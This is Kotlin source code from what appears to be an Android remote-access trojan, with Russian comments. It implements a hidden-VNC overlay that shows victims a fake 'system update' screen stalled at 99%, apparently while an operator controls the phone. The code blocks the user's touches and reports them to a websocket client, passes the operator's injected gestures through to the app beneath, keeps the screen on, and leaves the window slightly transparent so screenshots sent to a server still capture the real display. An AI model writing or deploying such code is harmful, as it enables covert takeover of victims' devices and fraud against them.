package team159.cc.screen

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.graphics.Canvas
import android.graphics.Color
import android.graphics.Paint
import android.graphics.PixelFormat
import android.graphics.RectF
import android.graphics.Typeface
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.TypedValue
import android.view.Gravity
import android.view.MotionEvent
import android.view.View
import android.view.WindowManager
import android.widget.FrameLayout
import android.widget.LinearLayout
import android.widget.TextView
import java.util.Locale

/**
 * HVNC-оверлей: фейковый экран «Установка обновления системы» через
 * TYPE_ACCESSIBILITY_OVERLAY (окно спецслужбы, отдельного разрешения не надо).
 *
 * Окно почти непрозрачно (alpha 0.99): жертва видит чёрный экран обновления,
 * а в захваченном кадре (takeScreenshot) под оверлеем остаётся ~1% реального
 * изображения — ScreenStreamer усиливает его перед отправкой на сервер.
 *
 * Прогресс: 1% каждые 4 секунды, зависает на 99%.
 */
object HvncOverlay {

    private const val WINDOW_ALPHA = 0.99f
    private const val TICK_MS = 4000L
    private const val MAX_PROGRESS = 99

    private val lock = Any()
    private var service: AccessibilityService? = null
    private var root: View? = null
    private var circle: ProgressCircleView? = null
    private var progress = 0
    private var blockerView: View? = null
    private var keepOnView: View? = null

    private val handler = Handler(Looper.getMainLooper())
    private val ticker = object : Runnable {
        override fun run() {
            if (!isActive) return
            if (progress < MAX_PROGRESS) {
                progress++
                circle?.setProgress(progress)
                handler.postDelayed(this, TICK_MS)
            }
        }
    }

    val isActive: Boolean
        get() = synchronized(lock) { root != null }

    fun attach(service: AccessibilityService) {
        synchronized(lock) { this.service = service }
    }

    fun detach(service: AccessibilityService) {
        synchronized(lock) {
            if (this.service === service) this.service = null
        }
        // Remove the touch blocker with the service reference still in hand,
        // since removeBlockerLocked() reads this.service which is now null.
        handler.post {
            val wm = service.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
            val blocker = synchronized(lock) { blockerView.also { blockerView = null } }
            if (blocker != null) try { wm.removeView(blocker) } catch (_: Exception) {}
            val keepOn = synchronized(lock) { keepOnView.also { keepOnView = null } }
            if (keepOn != null) try { wm.removeView(keepOn) } catch (_: Exception) {}
            hideLocked(service)  // pass captured service — this.service is already null here
        }
    }

    /** Включает/выключает оверлей. false — если спецслужба недоступна. */
    fun setEnabled(enabled: Boolean): Boolean {
        val svc = synchronized(lock) { service }
        return if (enabled) {
            if (svc == null) false else {
                show(svc)
                true
            }
        } else {
            hide()
            true
        }
    }

    /**
     * Переключает touchable-флаг окна. На момент инжекта жеста оверлей
     * делается not-touchable, чтобы тап прошёл в приложение под ним.
     */
    fun setTouchable(touchable: Boolean) {
        val svc = synchronized(lock) { service } ?: return
        val v = synchronized(lock) { root } ?: return
        handler.post {
            try {
                val wm = svc.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                val lp = v.layoutParams as WindowManager.LayoutParams
                lp.flags = if (touchable) {
                    lp.flags and WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE.inv()
                } else {
                    lp.flags or WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                }
                wm.updateViewLayout(v, lp)
            } catch (_: Exception) {
            }
        }
    }

    /** Добавляет поверх всего прозрачное окно, поглощающее тачи пользователя.
     *  dispatchGesture обходит оконную маршрутизацию, поэтому жесты оператора
     *  работают независимо от этого блокировщика. */
    fun blockTouch() {
        val svc = synchronized(lock) { service } ?: return
        handler.post {
            if (synchronized(lock) { blockerView } != null) return@post
            val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
            val appCtx = svc.applicationContext
            val v = object : View(svc) {
                init { setBackgroundColor(Color.TRANSPARENT) }
                // Прозрачный фон — пользователь не видит оверлей визуально,
                // но окно получает тачи (lp.alpha = 0 блокирует доставку событий, поэтому
                // прозрачность задаётся только через фон, а не через LayoutParams.alpha).
                override fun onTouchEvent(event: MotionEvent): Boolean {
                    val action = event.actionMasked
                    if (action == MotionEvent.ACTION_DOWN || action == MotionEvent.ACTION_POINTER_DOWN) {
                        val idx = if (action == MotionEvent.ACTION_POINTER_DOWN) event.actionIndex else 0
                        val w = width; val h = height
                        if (w > 0 && h > 0) {
                            val xNorm = event.getX(idx) / w
                            val yNorm = event.getY(idx) / h
                            (appCtx as? team159.cc.App)?.wsClient?.sendRaw(
                                """{"type":"event","event":"blocked_touch","x":$xNorm,"y":$yNorm}"""
                            )
                        }
                    }
                    return true
                }
            }
            val lp = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                    or WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                    or WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                PixelFormat.TRANSLUCENT,
            ).apply {
                // alpha намеренно НЕ устанавливается в 0: при lp.alpha == 0 WM не
                // доставляет тачи в окно, и блокировка не работает.
                gravity = Gravity.TOP or Gravity.START
            }
            try {
                wm.addView(v, lp)
                synchronized(lock) { blockerView = v }
            } catch (_: Exception) {}
        }
    }

    fun unblockTouch() {
        handler.post { removeBlockerLocked() }
    }

    /** Минимальное 1×1 px окно с FLAG_KEEP_SCREEN_ON — экран не гаснет пока окно живо. */
    fun setKeepScreenOn(enabled: Boolean) {
        val svc = synchronized(lock) { service } ?: return
        handler.post {
            if (enabled) {
                if (synchronized(lock) { keepOnView } != null) return@post
                val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
                val v = View(svc)
                val lp = WindowManager.LayoutParams(
                    1, 1,
                    WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                        or WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE
                        or WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON,
                    PixelFormat.TRANSLUCENT,
                ).apply { gravity = Gravity.TOP or Gravity.START }
                try {
                    wm.addView(v, lp)
                    synchronized(lock) { keepOnView = v }
                } catch (_: Exception) {}
            } else {
                val v = synchronized(lock) { keepOnView.also { keepOnView = null } } ?: return@post
                val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
                try { wm.removeView(v) } catch (_: Exception) {}
            }
        }
    }

    private fun removeBlockerLocked() {
        val v = synchronized(lock) { blockerView.also { blockerView = null } } ?: return
        val svc = synchronized(lock) { service } ?: return
        try {
            (svc.getSystemService(Context.WINDOW_SERVICE) as WindowManager).removeView(v)
        } catch (_: Exception) {}
    }

    private fun show(svc: AccessibilityService) {
        handler.post {
            hideLocked()
            val wm = svc.getSystemService(Context.WINDOW_SERVICE) as? WindowManager ?: return@post
            val view = buildView(svc)
            val lp = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN
                    or WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
                    or WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                    or @Suppress("DEPRECATION") WindowManager.LayoutParams.FLAG_FULLSCREEN
                    or WindowManager.LayoutParams.FLAG_HARDWARE_ACCELERATED,
                PixelFormat.TRANSLUCENT,
            ).apply {
                alpha = WINDOW_ALPHA
                gravity = Gravity.TOP or Gravity.START
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                    layoutInDisplayCutoutMode =
                        WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES
                }
            }
            try {
                wm.addView(view, lp)
            } catch (_: Exception) {
                return@post
            }
            synchronized(lock) { root = view }
            progress = 1
            circle?.setProgress(progress)
            handler.postDelayed(ticker, TICK_MS)
        }
    }

    private fun hide() {
        handler.post { hideLocked() }
    }

    private fun hideLocked(svcOverride: AccessibilityService? = null) {
        handler.removeCallbacks(ticker)
        val svc = svcOverride ?: synchronized(lock) { service }
        val v = synchronized(lock) { root } ?: return
        synchronized(lock) { root = null }
        circle = null
        if (svc != null) {
            try {
                (svc.getSystemService(Context.WINDOW_SERVICE) as WindowManager).removeView(v)
            } catch (_: Exception) {
            }
        }
    }

    private fun dp(ctx: Context, v: Float): Int =
        TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, ctx.resources.displayMetrics).toInt()

    private fun buildView(ctx: Context): View {
        val brand = Build.MANUFACTURER.orEmpty().trim().lowercase(Locale.ROOT)
            .ifEmpty { "android" }

        val rootView = FrameLayout(ctx).apply {
            setBackgroundColor(Color.BLACK)
            @Suppress("DEPRECATION")
            systemUiVisibility = (
                View.SYSTEM_UI_FLAG_FULLSCREEN
                    or View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    or View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    or View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    or View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    or View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            )
        }

        val center = LinearLayout(ctx).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER_HORIZONTAL
        }

        val brandView = TextView(ctx).apply {
            text = brand
            setTextColor(Color.WHITE)
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 38f)
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.NORMAL)
        }
        center.addView(brandView)

        val spacer1 = View(ctx)
        center.addView(spacer1, LinearLayout.LayoutParams(1, dp(ctx, 72f)))

        val circleView = ProgressCircleView(ctx, dp(ctx, 6f))
        val size = dp(ctx, 116f)
        center.addView(circleView, LinearLayout.LayoutParams(size, size))
        circle = circleView

        val spacer2 = View(ctx)
        center.addView(spacer2, LinearLayout.LayoutParams(1, dp(ctx, 40f)))

        val title = TextView(ctx).apply {
            text = "Установка обновления системы …"
            setTextColor(Color.parseColor("#E8E8E8"))
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 15f)
            gravity = Gravity.CENTER
        }
        center.addView(title)

        val sub = TextView(ctx).apply {
            text = "Устройство перезагрузится после\nзавершения установки."
            setTextColor(Color.parseColor("#59FFFFFF"))
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            gravity = Gravity.CENTER
            setPadding(dp(ctx, 32f), dp(ctx, 8f), dp(ctx, 32f), 0)
        }
        center.addView(sub)

        rootView.addView(
            center,
            FrameLayout.LayoutParams(
                FrameLayout.LayoutParams.WRAP_CONTENT,
                FrameLayout.LayoutParams.WRAP_CONTENT,
                Gravity.CENTER,
            ),
        )

        val powered = TextView(ctx).apply {
            text = "Powered by\nandroid"
            setTextColor(Color.parseColor("#3DDC84"))
            setTextSize(TypedValue.COMPLEX_UNIT_SP, 12f)
            gravity = Gravity.CENTER
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.BOLD)
        }
        val poweredLp = FrameLayout.LayoutParams(
            FrameLayout.LayoutParams.WRAP_CONTENT,
            FrameLayout.LayoutParams.WRAP_CONTENT,
            Gravity.BOTTOM or Gravity.CENTER_HORIZONTAL,
        )
        poweredLp.bottomMargin = dp(ctx, 56f)
        rootView.addView(powered, poweredLp)

        return rootView
    }

    /** Кольцевой прогресс с процентом в центре, как на экране OTA-обновления. */
    private class ProgressCircleView(context: Context, private val stroke: Int) : View(context) {

        private var progress = 0
        private val rect = RectF()

        private val trackPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.STROKE
            color = Color.parseColor("#26FFFFFF")
        }
        private val progressPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            style = Paint.Style.STROKE
            color = Color.WHITE
            strokeCap = Paint.Cap.ROUND
        }
        private val textPaint = Paint(Paint.ANTI_ALIAS_FLAG).apply {
            color = Color.WHITE
            textAlign = Paint.Align.CENTER
            typeface = Typeface.create(Typeface.DEFAULT, Typeface.NORMAL)
        }

        fun setProgress(p: Int) {
            progress = p.coerceIn(0, 100)
            invalidate()
        }

        override fun onDraw(canvas: Canvas) {
            super.onDraw(canvas)
            val pad = stroke / 2f + 2f
            rect.set(pad, pad, width - pad, height - pad)
            trackPaint.strokeWidth = stroke.toFloat()
            progressPaint.strokeWidth = stroke.toFloat()
            canvas.drawArc(rect, 0f, 360f, false, trackPaint)
            canvas.drawArc(rect, -90f, progress * 3.6f, false, progressPaint)
            textPaint.textSize = height * 0.22f
            val y = height / 2f - (textPaint.descent() + textPaint.ascent()) / 2f
            canvas.drawText("$progress%", width / 2f, y, textPaint)
        }
    }
}
